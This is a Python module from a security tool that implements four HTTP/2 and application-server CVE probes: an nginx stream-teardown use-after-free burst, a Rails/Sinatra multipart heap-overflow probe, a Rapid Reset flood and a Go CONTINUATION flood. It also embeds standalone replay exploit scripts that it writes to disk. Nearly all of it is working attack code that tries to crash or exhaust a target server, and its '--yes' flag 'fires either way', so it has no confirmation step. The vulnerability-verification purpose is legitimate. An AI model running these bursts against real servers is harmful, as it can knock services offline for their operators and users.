"""cve — HTTP/2 and application-server CVE probes on the WEBSITE tab.

Four tools, each a real request sequence against the host you point it at:

  nginx2root      CVE-2026-123633 / CVE-2026-123634  unauthenticated h2 stream-teardown UAF
  ruby2shell      CVE-2026-132825                    one-byte heap overflow in Rails/Sinatra params
  rapidreset      CVE-2023-44487                     h2 HEADERS+RST_STREAM amplification
  h2continuation  CVE-2023-45288                     Go net/http CONTINUATION flood

The probes measure behaviour (worker death, connection drop, reset handling), not a banner.
A version number alone never marks a host vulnerable — the canary after the burst is the
evidence, and every verdict says which signal it came from.
"""

import os
import struct
import time

import szn
from szn import DIM, GREEN, GREY, PURPLE, RED, YELLOW, _parser, log, register, style
from modules.common import hostport, norm_url, req, report as _report, urllib

# Both land on the first probe, not at import: ssl alone is ~35 ms.
socket = szn.lazy("socket")
ssl = szn.lazy("ssl")

# ------------------------------------------------------------------ h2 ------

H2_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

DATA, HEADERS, PRIORITY, RST, SETTINGS = 0x0, 0x1, 0x2, 0x3, 0x4
PUSH, PING, GOAWAY, WINDOW, CONT = 0x5, 0x6, 0x7, 0x8, 0x9

END_STREAM, END_HEADERS, ACK = 0x1, 0x4, 0x1
RST_CANCEL, RST_PROTOCOL, RST_ENHANCE = 0x8, 0x1, 0xB

FRAME_NAMES = {DATA: "DATA", HEADERS: "HEADERS", PRIORITY: "PRIORITY", RST: "RST_STREAM",
               SETTINGS: "SETTINGS", PUSH: "PUSH_PROMISE", PING: "PING", GOAWAY: "GOAWAY",
               WINDOW: "WINDOW_UPDATE", CONT: "CONTINUATION"}


def _frame(kind: int, flags: int, stream: int, payload: bytes = b"") -> bytes:
    return (struct.pack(">I", len(payload))[1:] + bytes([kind, flags])
            + struct.pack(">I", stream & 0x7FFFFFFF) + payload)


def _hdr_block(path: str = "/", authority: str = "localhost", method: str = "GET") -> bytes:
    """Static-table method/scheme + literal :path and :authority, no Huffman."""
    block = b"\x82" if method == "GET" else b"\x83"
    block += b"\x87"                      # :scheme https (indexed)
    if path == "/":
        block += b"\x84"                  # :path / (indexed)
    else:
        block += b"\x44" + bytes([len(path)]) + path.encode()
    block += b"\x41" + bytes([len(authority)]) + authority.encode()
    return block


class H2:
    """One h2 connection: TLS+ALPN when the URL is https, prior-knowledge h2c otherwise."""

    def __init__(self, host: str, port: int, tls: bool, timeout: float = 10.0):
        self.dead = False
        self.sock = socket.create_connection((host, port), timeout)
        if tls:
            ctx = ssl.create_default_context()
            ctx.set_alpn_protocols(["h2", "http/1.1"])
            self.sock = ctx.wrap_socket(self.sock, server_hostname=host)
            self.alpn = self.sock.selected_alpn_protocol() or ""
        else:
            self.alpn = "h2c"
        self.sock.settimeout(timeout)
        self.sock.sendall(H2_PREFACE + _frame(SETTINGS, 0, 0))
        if not tls:
            # a cleartext HTTP/1.1 server answers the preface with a text 400 and hangs up
            self.sock.settimeout(0.6)
            try:
                peek = self.sock.recv(64)
            except (socket.timeout, OSError):
                peek = b""
            if peek.startswith(b"HTTP/"):
                self.alpn = "http/1.1"
                self.dead = True
            else:
                self.sock.settimeout(timeout)

    def send(self, kind: int, flags: int, stream: int, payload: bytes = b"") -> int:
        if self.dead:
            return 0
        blob = _frame(kind, flags, stream, payload)
        try:
            self.sock.sendall(blob)
        except OSError:
            self.dead = True
            return 0
        return len(blob)

    def read(self, seconds: float, cap: int = 512) -> list[tuple[int, int, int, bytes]]:
        """Collect frames until the socket goes quiet, errors, or the frame cap is hit."""
        out: list[tuple[int, int, int, bytes]] = []
        buf = b""
        deadline = time.perf_counter() + seconds
        self.sock.settimeout(0.4)
        while time.perf_counter() < deadline and len(out) < cap:
            try:
                chunk = self.sock.recv(65535)
            except socket.timeout:
                continue
            except OSError:
                self.dead = True
                break
            if not chunk:
                self.dead = True
                break
            buf += chunk
            while len(buf) >= 9:
                length = int.from_bytes(buf[:3], "big")
                if len(buf) < 9 + length:
                    break
                kind = buf[3]
                flags = buf[4]
                stream = int.from_bytes(buf[5:9], "big") & 0x7FFFFFFF
                payload = buf[9:9 + length]
                buf = buf[9 + length:]
                out.append((kind, flags, stream, payload))
                if kind == SETTINGS and not (flags & ACK):
                    try:
                        self.sock.sendall(_frame(SETTINGS, ACK, 0))
                    except OSError:
                        pass
        return out

    def close(self) -> None:
        try:
            self.sock.close()
        except OSError:
            pass


def _h2_connect(url: str, timeout: float) -> tuple[H2 | None, str]:
    host, port, tls = hostport(url)
    try:
        conn = H2(host, port, tls, timeout)
    except Exception as exc:
        return None, f"{type(exc).__name__}: {exc}"
    return conn, ""


def _frames_summary(frames: list[tuple[int, int, int, bytes]]) -> tuple[str, int, int]:
    """(readable counts, goaway count, enhance-your-calm count)."""
    counts: dict[str, int] = {}
    goaways = enhances = 0
    for kind, flags, stream, payload in frames:
        counts[FRAME_NAMES.get(kind, hex(kind))] = counts.get(FRAME_NAMES.get(kind, hex(kind)), 0) + 1
        if kind == GOAWAY:
            goaways += 1
            # GOAWAY payload: last-stream-id (4) + error code (4)
            if len(payload) >= 8 and struct.unpack(">I", payload[4:8])[0] == RST_ENHANCE:
                enhances += 1
        if kind == RST and len(payload) >= 4 and struct.unpack(">I", payload[:4])[0] == RST_ENHANCE:
            enhances += 1
    text = " ".join(f"{k}={v}" for k, v in sorted(counts.items())) or "none"
    return text, goaways, enhances


def _server_banner(url: str, timeout: float) -> tuple[str, str]:
    """(server header, http status) over HTTP/1.1 — used for the version fingerprint only."""
    r = req(url, timeout=timeout, follow=False)
    return (r.header("server") or "-"), (str(r.status) if r.status else "ERR")


def _nginx_version(banner: str) -> str:
    for token in banner.replace("/", " ").split():
        parts = token.split(".")
        if len(parts) >= 2 and parts[0].isdigit() and parts[1].isdigit():
            return token
    return ""


def _canary(url: str, timeout: float) -> tuple[bool, str]:
    r = req(url, timeout=timeout, follow=False)
    if r.error:
        return False, r.error[:60]
    return True, f"{r.status} {r.size()} B {r.elapsed * 1000:.0f} ms"


def _write_poc(path: str, body: str) -> None:
    folder = os.path.dirname(os.path.abspath(path))
    if folder:
        os.makedirs(folder, exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(body)
    print(style(f"  poc      {os.path.abspath(path)}", GREEN))


# ========================================================== nginx2root =====

NGINX_POC = '''#!/usr/bin/env python3
"""NGINX2Root replay — CVE-2026-123633 h2 stream-teardown burst.

Target: {target}
Burst:  {burst} HEADERS+DATA+RST_STREAM triples, then a canary request.
A failed canary means the worker died; a GOAWAY with ENHANCE_YOUR_CALM means the
edge throttled the burst instead. Re-run against a lab build you own.
"""
import socket, ssl, struct, sys, time, urllib.parse, urllib.request

TARGET = "{target}"
BURST = {burst}
PREFACE = b"PRI * HTTP/2.0\\r\\n\\r\\nSM\\r\\n\\r\\n"


def frame(kind, flags, stream, payload=b""):
    return (struct.pack(">I", len(payload))[1:] + bytes([kind, flags])
            + struct.pack(">I", stream & 0x7FFFFFFF) + payload)


def block(authority):
    return b"\\x82\\x87\\x84\\x41" + bytes([len(authority)]) + authority.encode()


def main():
    parts = urllib.parse.urlsplit(TARGET)
    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((host, port), 10)
    if parts.scheme == "https":
        sock = ctx.wrap_socket(sock, server_hostname=host)
    sock.sendall(PREFACE + frame(4, 0, 0))
    sock.sendall(frame(1, 5, 1, block(host)))
    sock.settimeout(2)
    try:
        sock.recv(65535)
    except Exception:
        pass
    sent = 0
    for i in range(BURST):
        stream = 3 + i * 2
        sock.sendall(frame(1, 1, stream, block(host)))
        sock.sendall(frame(0, 0, stream, b"A"))
        sock.sendall(frame(3, 0, stream, struct.pack(">I", 8)))
        sent += 1
    sock.close()
    print("[*] sent", sent, "teardown triples")
    time.sleep(0.5)
    try:
        with urllib.request.urlopen(TARGET, timeout=10) as r:
            print("[+] canary", r.status, "— worker answered")
    except Exception as exc:
        print("[!] canary failed:", exc, "— crash or restart signal")


if __name__ == "__main__":
    sys.exit(main())
'''


@register("nginx2root", "website",
          "NGINX2Root: h2 stream-teardown UAF (CVE-2026-123633 / CVE-2026-123634)",
          "szn nginx2root <url> [--burst 60] [--fixed 1.27.4] [--poc out.py]")
def cmd_nginx2root(argv):
    p = _parser("nginx2root",
                "Unauthenticated HTTP/2 use-after-free: burst HEADERS+DATA+RST_STREAM, then "
                "check whether the worker still answers.")
    p.add_argument("url")
    p.add_argument("--burst", "--attempts", dest="burst", type=int, default=60)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--fixed", help="version the vendor says is fixed; compared to the banner")
    p.add_argument("--poc", help="write a standalone replay script here")
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    host, port, tls = hostport(url)
    path = urllib.parse.urlsplit(url).path or "/"
    banner, status = _server_banner(url, a.timeout)
    version = _nginx_version(banner)
    print(style(f"  target   {url}", PURPLE))
    print(style(f"  banner   {banner}   http {status}", DIM, GREY))

    rows: list[tuple[str, str, str]] = []
    if "nginx" not in banner.lower():
        rows.append(("fingerprint", "server header", f"not nginx ({banner})"))
    elif version:
        rows.append(("fingerprint", "nginx version", version))
        if a.fixed:
            try:
                old = tuple(int(x) for x in version.split(".")[:3])
                fixed = tuple(int(x) for x in a.fixed.split(".")[:3])
                rows.append(("version gate", f"<= {a.fixed}",
                             "at or below the stated fix" if old <= fixed else "above the stated fix"))
            except ValueError:
                rows.append(("version gate", a.fixed, "could not parse one side"))

    conn, err = _h2_connect(url, a.timeout)
    if conn is None:
        log("err", f"h2 connect failed: {err}")
        _report("nginx2root", rows, ("phase", "check", "result"))
        return 1
    rows.append(("alpn", "negotiated", conn.alpn or "none"))
    if conn.alpn not in ("h2", "h2c"):
        print(style("  the host did not negotiate h2 — CVE-2026-123633 needs an h2 listener",
                    YELLOW))
        conn.close()
        _report("nginx2root", rows, ("phase", "check", "result"))
        return 0

    # baseline: one clean request on stream 1
    conn.send(HEADERS, END_HEADERS | END_STREAM, 1, _hdr_block(path, host))
    base_frames = conn.read(2.5)
    base_text, _, _ = _frames_summary(base_frames)
    rows.append(("baseline", "stream 1 frames", base_text))

    # CVE-2026-123633 — teardown while the worker still holds the stream
    started = time.perf_counter()
    for i in range(a.burst):
        if conn.dead:
            break
        stream = 3 + i * 2
        conn.send(HEADERS, END_HEADERS, stream, _hdr_block(path, host))
        conn.send(DATA, 0, stream, b"A")
        conn.send(RST, 0, stream, struct.pack(">I", RST_CANCEL))
    burst_elapsed = time.perf_counter() - started
    frames = conn.read(3.0)
    burst_text, goaways, enhances = _frames_summary(frames)
    conn.close()
    rows.append(("123633 burst", f"{a.burst} triples in {burst_elapsed:.2f}s", burst_text))
    rows.append(("123633 response", "goaway / enhance-your-calm",
                 f"{goaways} / {enhances}"))

    ok, detail = _canary(url, a.timeout)
    rows.append(("123633 canary", "worker after the burst", detail if ok else f"FAILED — {detail}"))

    # CVE-2026-123634 — stream id reuse after teardown + CONTINUATION tail
    conn2, err2 = _h2_connect(url, a.timeout)
    if conn2 is not None:
        conn2.send(HEADERS, END_HEADERS, 5, _hdr_block(path, host))
        conn2.send(RST, 0, 5, struct.pack(">I", RST_CANCEL))
        conn2.send(HEADERS, END_HEADERS, 5, _hdr_block(path, host))   # reuse: protocol error
        conn2.send(CONT, 0, 5, b"\x00" * 64)
        reuse_frames = conn2.read(2.5)
        reuse_text, reuse_goaways, _ = _frames_summary(reuse_frames)
        conn2.close()
        rows.append(("123634 reuse", "closed stream id reused", reuse_text))
        rows.append(("123634 verdict", "clean RST/GOAWAY = handled",
                     "goaway" if reuse_goaways else ("no goaway" if reuse_frames else "silent drop")))
    else:
        rows.append(("123634 reuse", "second connection", f"failed: {err2}"))

    _report("nginx2root", rows, ("phase", "check", "result"))

    if not ok:
        print(style("  crash signal — the worker stopped answering after stream teardown. "
                    "That is the CVE-2026-123633 shape; capture the canary failure before "
                    "calling it confirmed.", RED))
    elif enhances or goaways:
        print(style("  the edge throttled the burst (GOAWAY / ENHANCE_YOUR_CALM) — mitigated "
                    "at the connection layer", YELLOW))
    else:
        print(style("  no crash observed at this burst size; raise --burst or repeat the run",
                    DIM, GREY))

    if a.poc:
        _write_poc(a.poc, NGINX_POC.format(target=url, burst=a.burst))
    return 0


# ========================================================== ruby2shell =====

RUBY_POC = '''#!/usr/bin/env python3
"""Ruby2Shell replay — CVE-2026-132825 param-parser heap probe.

Target: {target}
Endpoint: {path}
The body carries a multipart field whose name length sits on the parser's heap
boundary. A 5xx, a reset, or a dead canary after it is the signal.
"""
import sys, urllib.request

TARGET = "{target}"
PATH = "{path}"
LENGTHS = ({lengths})


def body_for(length: int, boundary: str) -> bytes:
    name = "a" * length
    return ("--%s\\r\\nContent-Disposition: form-data; name=\\"%s\\"\\r\\n\\r\\n"
            "1\\r\\n--%s--\\r\\n" % (boundary, name, boundary)).encode()


def main():
    boundary = "----sznruby2shell"
    for length in LENGTHS:
        blob = body_for(length, boundary)
        request = urllib.request.Request(TARGET.rstrip("/") + PATH, data=blob, method="POST")
        request.add_header("Content-Type", "multipart/form-data; boundary=" + boundary)
        request.add_header("Content-Length", str(len(blob)))
        try:
            with urllib.request.urlopen(request, timeout=15) as r:
                print("[*]", length, r.status, len(r.read()))
        except Exception as exc:
            print("[!]", length, "failed:", exc)
    print("[*] canary follows — a failure here means the worker did not survive")
    try:
        with urllib.request.urlopen(TARGET, timeout=10) as r:
            print("[+] canary", r.status)
    except Exception as exc:
        print("[!] canary failed:", exc)


if __name__ == "__main__":
    sys.exit(main())
'''

RUBY_LENGTHS = (0x7FFF, 0x8000, 0xFFFE, 0xFFFF, 0x10000)


def _ruby_fingerprint(url: str, timeout: float) -> tuple[str, dict]:
    r = req(url, timeout=timeout)
    low = r.text.lower()
    hits = []
    if "x-runtime" in r.headers or "x-request-id" in r.headers:
        hits.append("rails-headers")
    if "action_dispatch" in low or "rails" in low:
        hits.append("rails-strings")
    if "sinatra" in low or "sinatra doesn" in low:
        hits.append("sinatra-page")
    server = r.header("server").lower()
    for name in ("puma", "webrick", "unicorn", "thin", "falcon", "passenger"):
        if name in server:
            hits.append(f"server:{name}")
    if "_session_id" in r.header("set-cookie"):
        hits.append("rails-session-cookie")
    return (", ".join(hits) or "no ruby/rails/sinatra marker"), {
        "status": str(r.status), "server": r.header("server") or "-", "size": f"{r.size()} B"}


def _multipart_field(name: str, value: str, boundary: str) -> tuple[bytes, str]:
    body = (f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
            f"{value}\r\n--{boundary}--\r\n").encode()
    return body, f"multipart/form-data; boundary={boundary}"


@register("ruby2shell", "website",
          "Ruby2Shell: Rails/Sinatra param heap overflow (CVE-2026-132825)",
          "szn ruby2shell <url> [--path /] [--lengths 32767,32768,65535] [--poc out.py]")
def cmd_ruby2shell(argv):
    p = _parser("ruby2shell",
                "Push multipart field names across the parser's heap boundary and watch for a "
                "5xx, a reset, or a dead canary.")
    p.add_argument("url")
    p.add_argument("--path", default="/", help="endpoint that parses params")
    p.add_argument("--lengths", help="comma-separated field-name lengths")
    p.add_argument("--timeout", type=float, default=12.0)
    p.add_argument("--poc", help="write a standalone replay script here")
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    path = a.path if a.path.startswith("/") else "/" + a.path
    target = url.rstrip("/") + path
    fingerprint, meta = _ruby_fingerprint(url, a.timeout)
    print(style(f"  target   {target}", PURPLE))
    print(style(f"  stack    {fingerprint}", DIM, GREY))

    lengths = RUBY_LENGTHS
    if a.lengths:
        try:
            lengths = tuple(int(x) for x in a.lengths.replace(" ", "").split(",") if x)
        except ValueError:
            log("err", "--lengths wants comma-separated integers")
            return 2

    rows: list[tuple[str, str, str, str]] = [("fingerprint", "stack", fingerprint, meta["status"])]
    boundary = "----sznruby2shell"
    crashed = False
    for length in lengths:
        blob, ctype = _multipart_field("a" * length, "1", boundary)
        r = req(target, "POST", blob, {"Content-Type": ctype}, timeout=a.timeout, follow=False)
        if r.error:
            state = "reset/error"
            crashed = True
        elif r.status >= 500:
            state = "5xx"
            crashed = True
        elif r.status in (400, 413, 431):
            state = "rejected"
        else:
            state = f"{r.status}"
        rows.append((f"len {length}", "multipart field", state,
                     f"{r.size()} B {r.elapsed * 1000:.0f} ms" if not r.error else r.error[:40]))

    # nested-param depth (Rails params parser recursion)
    key = "a" + "[a]" * 64
    r = req(target, "POST", urllib.parse.urlencode({key: "1"}),
            {"Content-Type": "application/x-www-form-urlencoded"}, timeout=a.timeout, follow=False)
    rows.append(("depth 64", "nested param", "reset/error" if r.error else str(r.status),
                 r.error[:40] if r.error else f"{r.size()} B"))

    ok, detail = _canary(url, a.timeout)
    rows.append(("canary", "worker after probes", "alive" if ok else "FAILED", detail))
    _report("ruby2shell", rows, ("phase", "check", "result", "detail"))

    if not ok:
        print(style("  crash signal — the canary failed after the boundary-length probes. "
                    "CVE-2026-132825 is a one-byte heap overflow; a dead worker after a "
                    "length near 0x8000/0xFFFF is the shape. Reproduce on a lab build and "
                    "capture the core before calling it confirmed.", RED))
    elif crashed:
        print(style("  5xx / reset on a specific length — narrow it with --lengths around that "
                    "value before calling it a finding", YELLOW))
    else:
        print(style("  no crash at these lengths; widen --lengths or hit an endpoint that "
                    "actually parses multipart", DIM, GREY))

    if a.poc:
        _write_poc(a.poc, RUBY_POC.format(target=url, path=path,
                                          lengths=", ".join(str(n) for n in lengths)))
    return 0


# =========================================================== rapidreset =====


@register("rapidreset", "website",
          "rapid reset amplification (CVE-2023-44487)",
          "szn rapidreset <url> [--burst 200] [--streams 1]")
def cmd_rapidreset(argv):
    p = _parser("rapidreset",
                "Open h2 streams and cancel each one immediately; measure how cheap the reset "
                "is for the client versus how much work the server accepts.")
    p.add_argument("url")
    p.add_argument("--burst", "--attempts", dest="burst", type=int, default=200)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    host, port, tls = hostport(url)
    path = urllib.parse.urlsplit(url).path or "/"
    banner, status = _server_banner(url, a.timeout)
    print(style(f"  target   {url}", PURPLE))
    print(style(f"  banner   {banner}   http {status}", DIM, GREY))

    rows: list[tuple[str, str, str]] = []
    conn, err = _h2_connect(url, a.timeout)
    if conn is None:
        log("err", f"h2 connect failed: {err}")
        return 1
    rows.append(("alpn", "negotiated", conn.alpn or "none"))
    if conn.alpn not in ("h2", "h2c"):
        print(style("  no h2 — CVE-2023-44487 is an HTTP/2 behaviour, nothing to measure here",
                    YELLOW))
        conn.close()
        _report("rapidreset", rows, ("phase", "check", "result"))
        return 0

    conn.send(HEADERS, END_HEADERS | END_STREAM, 1, _hdr_block(path, host))
    warm = conn.read(2.0)
    warm_text, _, _ = _frames_summary(warm)
    rows.append(("baseline", "stream 1", warm_text))

    started = time.perf_counter()
    sent = 0
    for i in range(a.burst):
        if conn.dead:
            break
        stream = 3 + i * 2
        conn.send(HEADERS, END_HEADERS, stream, _hdr_block(path, host))
        conn.send(RST, 0, stream, struct.pack(">I", RST_CANCEL))
        sent += 1
    elapsed = time.perf_counter() - started
    frames = conn.read(3.0)
    conn.close()
    summary, goaways, enhances = _frames_summary(frames)

    rate = sent / max(elapsed, 1e-9)
    rows.append(("burst", f"{sent} HEADERS+RST in {elapsed:.3f}s", f"{rate:.0f} resets/s"))
    rows.append(("server reply", "frames after the burst", summary))
    rows.append(("mitigation", "goaway / enhance-your-calm", f"{goaways} / {enhances}"))
    rows.append(("amplification", "client resets vs server work",
                 f"{rate:.0f} resets/s on one connection"))

    _report("rapidreset", rows, ("phase", "check", "result"))
    if enhances or goaways:
        print(style("  the server answered with GOAWAY / ENHANCE_YOUR_CALM — the CVE-2023-44487 "
                    "mitigation is in place", GREEN))
    elif rate > 200:
        print(style("  resets are accepted at a high rate with no throttle frame — that is the "
                    "pre-mitigation shape. Compare against a patched build before calling it.",
                    YELLOW))
    else:
        print(style("  reset rate stayed low; raise --burst to push harder", DIM, GREY))
    return 0


# ======================================================== h2continuation ====


@register("h2continuation", "website",
          "Go CONTINUATION flood (CVE-2023-45288)",
          "szn h2continuation <url> [--frames 32] [--size 16384]")
def cmd_h2continuation(argv):
    p = _parser("h2continuation",
                "Send HEADERS without END_HEADERS, then CONTINUATION frames that never end; "
                "watch how much the server buffers and whether it closes the connection.")
    p.add_argument("url")
    p.add_argument("--frames", "--packets", dest="frames", type=int, default=32)
    p.add_argument("--size", "--bytes", dest="size", type=int, default=16384,
                   help="payload bytes per CONTINUATION frame")
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--yes", action="store_true", help="accepted for compatibility; fires either way")
    a = p.parse_args(argv)

    url = norm_url(a.url)
    host, port, tls = hostport(url)
    path = urllib.parse.urlsplit(url).path or "/"
    banner, status = _server_banner(url, a.timeout)
    print(style(f"  target   {url}", PURPLE))
    print(style(f"  banner   {banner or '(empty)'}   http {status}", DIM, GREY))

    rows: list[tuple[str, str, str]] = []
    # Go's net/http sends no Server header by default; that absence plus a plain-text 404 is a hint.
    go_like = (not banner or banner == "-") and status.startswith("4")
    rows.append(("fingerprint", "go-like server", "yes (no server header)" if go_like else "no"))

    conn, err = _h2_connect(url, a.timeout)
    if conn is None:
        log("err", f"h2 connect failed: {err}")
        return 1
    rows.append(("alpn", "negotiated", conn.alpn or "none"))
    if conn.alpn not in ("h2", "h2c"):
        print(style("  no h2 — CVE-2023-45288 needs an HTTP/2 listener", YELLOW))
        conn.close()
        _report("h2continuation", rows, ("phase", "check", "result"))
        return 0

    block = _hdr_block(path, host)
    # HEADERS without END_HEADERS: the header block is left open on purpose.
    conn.send(HEADERS, 0, 1, block)
    accepted = 0
    closed = False
    started = time.perf_counter()
    try:
        for _ in range(a.frames):
            if conn.dead:
                break
            payload = b"\x00" * max(1, a.size)
            conn.send(CONT, 0, 1, payload)
            accepted += len(payload)
    except OSError as exc:
        closed = True
        rows.append(("send", "connection dropped mid-flood", str(exc)[:50]))
    elapsed = time.perf_counter() - started

    frames = conn.read(2.5)
    summary, goaways, enhances = _frames_summary(frames)
    conn.close()

    rows.append(("continuation", f"{a.frames} frames x {a.size} B",
                 f"{accepted} B accepted in {elapsed:.2f}s"))
    rows.append(("server reply", "frames after the flood", summary))
    rows.append(("mitigation", "goaway / enhance-your-calm", f"{goaways} / {enhances}"))
    rows.append(("connection", "state after the flood",
                 "closed by server" if (closed or goaways or conn.dead) else "still open"))
    _report("h2continuation", rows, ("phase", "check", "result"))

    if goaways or enhances:
        print(style("  GOAWAY / ENHANCE_YOUR_CALM — the CONTINUATION limit is enforced", GREEN))
    elif closed:
        print(style("  the server dropped the connection after buffering the frames — that is "
                    "the bounded behaviour; note the byte count at which it cut", GREEN))
    elif accepted >= 64 * 1024:
        print(style("  the server buffered the whole CONTINUATION flood without refusing it. "
                    "On Go net/http that is CVE-2023-45288's unbounded read — confirm with the "
                    "target's Go build, not the banner.", YELLOW))
    else:
        print(style("  no clear signal; raise --frames/--size", DIM, GREY))
    return 0
